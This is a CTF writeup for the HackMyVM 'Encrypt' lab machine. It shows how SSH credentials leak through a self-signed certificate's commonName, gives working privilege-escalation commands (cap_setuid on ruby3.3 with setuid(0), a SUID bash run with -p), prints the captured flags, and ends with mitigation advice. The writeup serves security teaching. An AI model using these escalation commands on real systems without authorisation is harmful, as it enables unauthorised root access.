---
layout: page
title: "Encrypt - HackMyVM Writeup"
subtitle: "Complete walkthrough detailing a self-signed TLS certificate whose commonName leaks SSH credentials, a hand-written Ruby capability scanner missing getcap, cap_setuid on /usr/bin/ruby3.3 and an unexpected SUID bash root on Debian Linux"
permalink: /ctf/writeups/hackmyvm/encrypt/
platform: hackmyvm
machine_name: "Encrypt"
difficulty: Easy
os: Linux
---

## 🔍 Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Encrypt" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Encrypt</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## 🗺 Attack Path Overview

```mermaid
graph TD
    A["Recon: SSH :22 (OpenSSH 10.0p2) - HTTPS :443 (Apache httpd 2.4.67 Debian default page)"] --> B["TLS certificate is self-signed: Subject = Issuer CN=iot:Goat123!, RSA 2048, valid 2026-05-26 to 2027-05-26"]
    B --> C["Nmap ssl-cert already prints the commonName; split on ':' -> username iot, password Goat123!"]
    C --> D["SSH login iot:Goat123! -> uid=1000(iot), hostname encrypt, Debian 13 trixie -> /home/iot/user.txt -> user flag"]
    D --> E["getcap, setcap and python3 are missing - Ruby + Fiddle getxattr scan streamed over stdin finds every security.capability xattr"]
    E --> F["38,976 files scanned: 2 with capabilities (/usr/bin/ruby3.3 cap_setuid=ep + stock gst-ptp-helper), 13 SUID-root (12 baseline + 1 unexpected)"]
    F --> G["Vector A: /usr/bin/ruby3.3 -e 'Process::Sys.setuid(0); exec /bin/bash' -> uid=0(root) -> /root/root.txt"]
    F --> H["Vector B: /var/tmp/.suid_bash -p (4755 root, 30 Apr 2026) -> euid=0(root) -> same /root/root.txt"]
    G --> I["Both vectors agree and file SHA-256 equals hash of flag + newline -> root flag"]
    H --> I
```

> [!NOTE]
> This writeup details the complete attack path for the **Encrypt** machine on the **HackMyVM** platform. Every stage was driven by an exclusive end-to-end Python solver (`hmv_encrypt_solver.py`) and its artifacts — no off-the-shelf exploit was required. The name is the hint: the only "encryption" here is the self-signed TLS certificate on 443, whose commonName is an SSH credential. Root comes from a capability on Ruby that the box deliberately hides by omitting `getcap`, with a stray SUID bash as a second independent path.

---

## 🛰 Phase 1: Reconnaissance & Enumeration

### 1. Host Discovery & Port Scanning

```bash
nmap -sT -Pn -n -p- --max-rate 2500 -T4 --max-retries 1 -oN full_tcp.txt 192.168.100.45
nmap -sT -sV -sC -Pn -n -p22,443 -oN services_detailed.txt 192.168.100.45
```

The full sweep finished in 26.31 s (65,533 ports closed) and the detailed scan in 13.52 s.

#### Open Ports:
- **Port 22/tcp**: SSH - OpenSSH 10.0p2 Debian 7+deb13u2 (protocol 2.0)
- **Port 443/tcp**: HTTPS - Apache httpd 2.4.67 ((Debian)), `ssl-cert` subject `commonName=iot:Goat123!`, `http-title: Apache2 Debian Default Page: It works`

Only two services. Nmap's `ssl-cert` script reports the certificate validity as `2026-05-26T17:58:58` to `2027-05-26T17:58:58` and `tls-alpn: http/1.1`.

### 2. The TLS Certificate on :443

The detailed Nmap output already prints the commonName, but the certificate is worth pulling directly for the full picture:

```bash
openssl s_client -connect 192.168.100.45:443 -servername 192.168.100.45 </dev/null \
  2>/dev/null | openssl x509 -noout -subject -issuer -serial -dates -fingerprint -sha256
```

What it shows (`loot/solver_run/tls_cert_dump.txt`, raw DER in `loot/solver_run/certificate.der`):

```
version            = v3
serial             = 55BD649FA62D1DA50AC9A9F0A417E2AC0CADD59D
signature_algorithm= sha256WithRSAEncryption
issuer             = CN=iot:Goat123!
subject            = CN=iot:Goat123!
not_before         = 2026-05-26T17:58:58Z
not_after          = 2027-05-26T17:58:58Z
public_key         = RSA 2048-bit e=65537
extensions         = present
```

- Self-signed (`Subject` equals `Issuer`), 787-byte DER.
- Negotiated as TLSv1.3 with `TLS_AES_256_GCM_SHA384`, ALPN `http/1.1`.
- DER SHA-256 `0d9e42306f0ea388fff5415a7ffed3f14fbca62548da865e678e14d89a42d398`, SHA-1 `37d1c506b5c4b97c4bcf0736d73eebdde1c889dd`.

The commonName is not a hostname. Split on the colon it reads as a username `iot` and a password `Goat123!`. A review on the machine page by `shyhat` says it best: *"I was hoping for something related to encryption. I guess the credentials in the SSL certificate qualify."*

### 3. The Web Server on :443

- `https://192.168.100.45/` serves the stock Debian Apache placeholder page; the body title is `Apache2 Debian Default Page: It works` and the server header is `Apache/2.4.67 (Debian)`.
- No application routes, forms, cookies, JavaScript logic or authentication were observed — the page is a static default index, so the certificate examination above is the entire web-enumeration result.

---

## ⚡ Phase 2: Foothold - Certificate CN Credentials

### 1. Credential Disclosure in the Certificate

The self-signed certificate reuses one string for both Subject and Issuer: `CN=iot:Goat123!`. Nothing hides it — `nmap -sC` prints it, and `openssl s_client` confirms it. The colon is the separator; there is no second source to correlate or brute-force.

| Certificate field | Value |
|-------------------|-------|
| Subject | `CN=iot:Goat123!` |
| Issuer | `CN=iot:Goat123!` |
| Serial | `55BD649FA62D1DA50AC9A9F0A417E2AC0CADD59D` |
| Validity | `2026-05-26T17:58:58Z` to `2027-05-26T17:58:58Z` |
| Key | RSA 2048-bit (`e=65537`), SHA-256 with RSA |
| DER SHA-256 | `0d9e42306f0ea388fff5415a7ffed3f14fbca62548da865e678e14d89a42d398` |

### 2. SSH as `iot`

```console
$ ssh iot@192.168.100.45        # password: Goat123!

$ id
uid=1000(iot) gid=1000(iot) groupes=1000(iot),100(users)

$ hostname
encrypt

$ uname -a
Linux encrypt 6.12.74+deb13+1-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.12.74-2 (2026-03-08) x86_64 GNU/Linux

$ cat /etc/os-release
PRETTY_NAME="Debian GNU/Linux 13 (trixie)"
VERSION_ID="13"
VERSION_CODENAME=trixie
DEBIAN_VERSION_FULL=13.4

$ ls -la /home/iot
-rw------- 1 iot iot    22 May 28  2026 .bash_history
-rw-r--r-- 1 iot iot   220 May 28  2026 .bash_logout
-rw-r--r-- 1 iot iot  3526 May 28  2026 .bashrc
drwxrwxr-x 3 iot iot  4096 May 28  2026 .local
-rw-r--r-- 1 iot iot   807 May 28  2026 .profile
-rw-rw-r-- 1 iot iot    65 May 28  2026 user.txt

$ cat /home/iot/user.txt
8a86e2c71318c41c30c442a0605af4e638de10f2476a70d0d054c19070db1a9d

$ sha256sum /home/iot/user.txt
75171e90de37574a291fa941fde7fe2421cad622b94cb8448869be7a4cb3f5f8  /home/iot/user.txt
```

The flag is 64 lowercase hex characters stored with a trailing newline, so the file is 65 bytes and its SHA-256 equals the hash of `flag + "\n"`.

---

## 🔑 Phase 3: Privilege Escalation

### 1. Enumeration Without `getcap`

The hint ("Enumeration will always be your friend.") matters most here: the usual helpers are missing from the image.

```bash
command -v getcap setcap python3 ruby3.3 ruby 2>/dev/null
find / -perm -4000 -type f -ls 2>/dev/null | head -50
ls -la /home /etc/credstore /etc/credstore.encrypted 2>&1
```

- `getcap`, `setcap` and `python3` are all **absent**, so `getcap -r /` is not available.
- `/usr/bin/ruby3.3` (Ruby 3.3.8) is installed, and Ruby's standard-library `Fiddle` can call `getxattr(2)` directly.

The solver therefore streams a small Ruby script over SSH stdin into `/usr/bin/ruby3.3`: it walks `/` (skipping pseudo-filesystems), `lstat`s each regular file, reads the `security.capability` xattr through `Fiddle`, decodes the v1/v2/v3 capability header into names (`CAP_SETUID`, ...), and also lists SUID-root files. Full output in `loot/solver_run/ruby_scan_out.txt`; one-line summary:

```
files=38976 suid_root=13 suid_baseline=12 suid_unexpected=1 sgid_root=0 with_caps=2
```

| Result | Path | Details |
|--------|------|---------|
| **Unexpected capability** | `/usr/bin/ruby3.3` | permitted `0x0000000000000080` = `cap_setuid`, effective `1`, revision 2, raw `0100000280000000000000000000000000000000` |
| Stock capability | `/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper` | `cap_net_bind_service,cap_net_admin,cap_sys_nice` (`0x801400`) — standard GStreamer helper |
| **Unexpected SUID** | `/var/tmp/.suid_bash` | mode `4755`, `root:root`, 1,298,416 bytes, 30 April 2026 — not a Debian file |
| Stock SUID (12) | `/usr/bin/{newgrp,umount,passwd,gpasswd,mount,chfn,sudo,chsh,su}`, dbus launch helper, polkit helper, `ssh-keysign` | baseline Debian set |

Other observations: `/home` contains only `iot`; `/etc/credstore` and `/etc/credstore.encrypted` are empty; `iot`'s `.bash_history` is 22 bytes.

### 2. Vector A - `cap_setuid=ep` on `/usr/bin/ruby3.3`

The kernel grants `cap_setuid` to the Ruby process on `execve`, and Ruby exposes `setuid(2)` through `Process::Sys.setuid`. Setting the UIDs to 0 from a permitted-capability process succeeds, leaving the interpreter at `euid=0`:

```bash
/usr/bin/ruby3.3 -e 'Process::Sys.setuid(0); exec("/bin/bash", "--norc", "--noprofile")'
# inside the new shell (real, effective and saved UIDs are all 0; gid stays 1000):
id            # uid=0(root) gid=1000(iot) groupes=1000(iot),100(users)
cat /root/root.txt
```

The identity transition captured by the solver (`loot/solver_run/exploit_ruby_cap.txt`):

```
before:  Uid: 1000 1000 1000 1000   Gid: 1000 1000 1000 1000   CapPrm=CapEff=0000000000000080
after:   Uid: 0 0 0 0               Gid: 1000 1000 1000 1000   CapPrm=CapEff=0000000000000080
```

`/root/root.txt` is mode `0664` (`-rw-rw-r-- root root`, 65 bytes), so `uid 0` is all that is needed to read it. `NoNewPrivs` stays `0` throughout.

### 3. Vector B - `/var/tmp/.suid_bash`

The second unexpected finding is a SUID-root copy of bash left in `/var/tmp`:

```
/var/tmp/.suid_bash   -rwsr-xr-x root root 1298416  Apr 30  2026
```

`bash -p` keeps the effective UID it was started with instead of dropping it:

```bash
/var/tmp/.suid_bash -p
# id -> uid=1000(iot) gid=1000(iot) euid=0(root) groupes=1000(iot),100(users)
cat /root/root.txt
```

`loot/solver_run/exploit_suid_bash.txt` records `Uid: 1000 0 0 0` with the full capability set (`CapPrm=CapEff=CapBnd=000001ffffffffff`) and the same flag. A review by `m4ple` on the machine page — *"Easy, two intended ways to reach root"* — matches the two vectors found independently by the scan; the solver requires both to agree on the root flag.

### 4. Author Artifacts in `/root`

With `euid=0` the root home directory is readable:

```
/root:
  .bash_history   -rw------- root root  579
  .bashrc         -rw-r--r-- root root  607
  .lesshst        -rw------- root root   20
  .local/         drwxrwxr-x root root 4096
  .profile        -rw-r--r-- root root  132
  .ssh/           drwx------ root root 4096
  root.txt        -rw-rw-r-- root root   65
```

`/root/.bash_history` spells out how the capability path was created: `apt install ruby`, failed unprivileged `setcap` attempts, `sudo apt install -y libcap2-bin`, then the working `sudo setcap cap_setuid+ep /usr/bin/ruby3.3`; finally `adduser iot`, `userdel -r me`, `nano root.txt`. It also shows the interpreter is named `ruby3.3`, which is why the solver selects the interpreter that *carries* the capability rather than hard-coding `/usr/bin/ruby`.

### 5. Decoys Evaluated and Discarded

- **Apache default page on :443** — static placeholder; the only useful data on the web server is the certificate CN.
- **`gst-ptp-helper` capabilities** — standard GStreamer PTP helper set; `cap_sys_nice` does not grant file read and the helper is not a general-purpose interpreter.
- **Stock SUID binaries** — `su`, `sudo`, `mount`, `passwd`, `ssh-keysign`, polkit, dbus all carry Debian's default permissions.
- **`/etc/credstore`, `/etc/credstore.encrypted`** — empty; no additional credentials.
- **`/home/iot/.bash_history`** — 22 bytes, no secrets.

### 6. Cleanup

The solver streams every script over SSH stdin (`base64 -d | ruby` or `bash`) and writes nothing to the target filesystem. Its cleanup block (`loot/solver_run/cleanup.txt`) records:

- `staging_files=0` — no `vq_*` staging files in `/tmp`, `/var/tmp`, `/dev/shm` or `/home/iot`;
- `/tmp` holds only the standard `.font-unix`, `.ICE-unix`, `.X11-unix`, `.XIM-unix` and `systemd-private-*` entries; `/dev/shm` is empty;
- `/var/tmp` holds only the pre-existing `.suid_bash` (30 April 2026) and the systemd-private directories;
- `/home/iot` is unchanged — the same six entries, all dated 28 May 2026;
- the `cap_setuid` xattr was not modified: it is the machine's intended finding.

---

## 🤖 Automated Exploitation

**`tools/hmv_encrypt_solver.py`** — IP-only, self-contained chain (Python 3 + `paramiko`):

1. **TLS stage** (`tls_cert_dump.txt`, `certificate.der`): opens a raw TLS connection to `:443` without verification, saves the DER certificate, records the negotiated TLS version/cipher, serial, signature algorithm, issuer, subject, validity and public-key type, and extracts the credentials from the CN.
2. **SSH stage** (`ssh_evidence.txt`, `id.txt`): logs in with the CN credential and collects `id`, `hostname`, `uname -a`, `/etc/os-release`, the `/home` and `/home/iot` listings, `user.txt`, its SHA-256, and the `user.txt` file itself.
3. **Discovery stage** (`ruby_scan_out.txt`): locates the Ruby interpreter, streams a Ruby + Fiddle `getxattr` / SUID scanner to it over stdin, and parses the result into capability and SUID candidates against a stock Debian baseline.
4. **Vector A** (`exploit_ruby_cap.txt`): exploits the interpreter holding `cap_setuid` with `Process::Sys.setuid(0)`, recording `RUBY_VERSION`, `RUBY_PLATFORM`, `/proc/self/status` before and after, the `user.txt` SHA-256, the root flag and its SHA-256, the `/root` listing, `/root/.bash_history`, and the `/etc/credstore*` checks.
5. **Vector B** (`exploit_suid_bash.txt`): runs the unexpected SUID shell with `-p` and reads the flag independently.
6. **Verification**: requires the vectors to agree, checks each `root.txt` SHA-256 against `flag + "\n"`, and records the cleanup state (`cleanup.txt`). The summary is written to `summary.txt`; aggregated flags to `flags.txt`, `user_flag.txt`, `root_flag.txt`.

```bash
python tools/hmv_encrypt_solver.py 192.168.100.45
# exit code 0 = both flags recovered and verified
#             1 = recon/SSH failure, 2 = discovery/exploit failure
# optional: --outdir DIR (default ../loot/solver_run), --https-port 443,
#           --ssh-port 22, --user USER --password PASS (overrides the CN credential)
```

Verified run (generated `2026-12-16T16:48:38Z`, exit `0`, both flags): artifacts in `loot/solver_run/` — `certificate.der`, `tls_cert_dump.txt`, `id.txt`, `ssh_evidence.txt`, `user_flag.txt`, `root_flag.txt`, `ruby_scan_out.txt`, `exploit_ruby_cap.txt`, `exploit_suid_bash.txt`, `cleanup.txt`, `summary.txt`, `flags.txt`. Highlights: 38,976 files scanned, 2 capability-bearing binaries, 13 SUID-root binaries (12 baseline + 1 unexpected), and both vectors returning `bc06e6ee33aee532901fc6cd2926ea0789751a6bfd47f7dea5654cdf68418b85`.

---

## 🎯 Key Takeaways & Mitigation

1. **Do not put credentials in certificate fields**: `CN=iot:Goat123!` in a public, self-signed cert leaked both the username and password to anyone running `nmap -sC` or `openssl s_client`. Certificates are public; use neutral identifiers (`encrypt`, `encrypt.local`) and never secrets.
2. **Avoid a default "It works" HTTPS site with a login-relevant certificate**: the placeholder page added nothing, but it advertised the certificate. A real service should use a properly issued certificate with a hostname CN/SAN.
3. **Audit file capabilities from a baseline**: `cap_setuid=ep` on an interpreter (`ruby3.3`) is equivalent to a root password. Remove the capability with `setcap -r`, and treat interpreter binaries as capability-sensitive in configuration management.
4. **Do not rely on the absence of `getcap` as a control**: omitting `libcap2-bin` and `python3` slowed enumeration but did not stop it — Ruby's `Fiddle` read `security.capability` directly. Attackers can always write the xattr check by hand; the fix is removing the misconfigured capability, not hiding the tooling.
5. **Hunt stray SUID binaries outside package paths**: `/var/tmp/.suid_bash` (4755, root, dated 30 April 2026) was a second, independent root shell. SUID baselines should flag any unexpected SUID file, especially in `/tmp`, `/var/tmp` or `/dev/shm`.
6. **Check reviewer notes as corroboration, not as a shortcut**: the two vectors found by the scan matched both the author's `.bash_history` setup and the "two intended ways" review.

---

*Writeup by: vulnquest58 | Date: 16 December 2026*
